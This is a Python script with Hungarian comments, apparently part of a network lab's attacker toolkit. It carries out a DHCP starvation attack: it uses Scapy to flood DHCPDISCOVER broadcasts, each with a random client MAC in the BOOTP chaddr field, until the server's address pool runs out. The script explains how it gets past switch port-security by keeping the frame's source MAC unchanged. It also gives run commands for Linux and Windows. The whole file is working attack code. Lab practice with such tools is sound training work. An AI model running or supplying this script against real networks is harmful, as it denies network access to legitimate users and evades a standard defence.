#!/usr/bin/env python3
r"""Kimeríti a DHCP-poolt egyedi ügyfél-MAC-okkal küldött DISCOVER-ekkel.

Futtatás (Linux/macOS): sudo python dhcp_starve.py eth0 250
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\dhcp_starve.py "Ethernet" 250
"""
import random, sys
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges


def rand_client_mac():
    """Véletlen 6 bájtos ügyfél-MAC a BOOTP.chaddr-hoz (a DHCP szerver
    az első 6 bájtot használja kliens-azonosítóként)."""
    return bytes(random.getrandbits(8) for _ in range(6))


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    n = int(sys.argv[2]) if len(sys.argv) > 2 else 250
    conf.iface = iface
    real_mac = mac_of(iface)
    print(f"[*] {n} DHCPDISCOVER különböző ügyfél-MAC-okkal a(z) {iface}-n...")
    print("    (a keret L2 forrás-MAC-je változatlan, így a port-security nem lép közbe)")
    for i in range(n):
        # A BOOTP hlen=6, ezért a szerver csak az első 6 bájtot nézi:
        # ott minden DISCOVERnek más MAC-nak kell lennie.
        chaddr = rand_client_mac().ljust(16, b"\x00")
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=real_mac) /
              IP(src="0.0.0.0", dst="255.255.255.255") / UDP(sport=68, dport=67) /
              BOOTP(chaddr=chaddr, xid=random.randint(1, 2**32 - 1), flags=0x8000) /
              DHCP(options=[("message-type", "discover"),
                            ("param_req_list", [1, 3, 6, 15, 51]), "end"]),
              verbose=0)
        if (i + 1) % 25 == 0:
            print(f"[+] {i + 1} DISCOVER elküldve")
    print("[!] Kész. Nézd: 'show ip dhcp binding' az R1-en.")


if __name__ == "__main__":
    main()
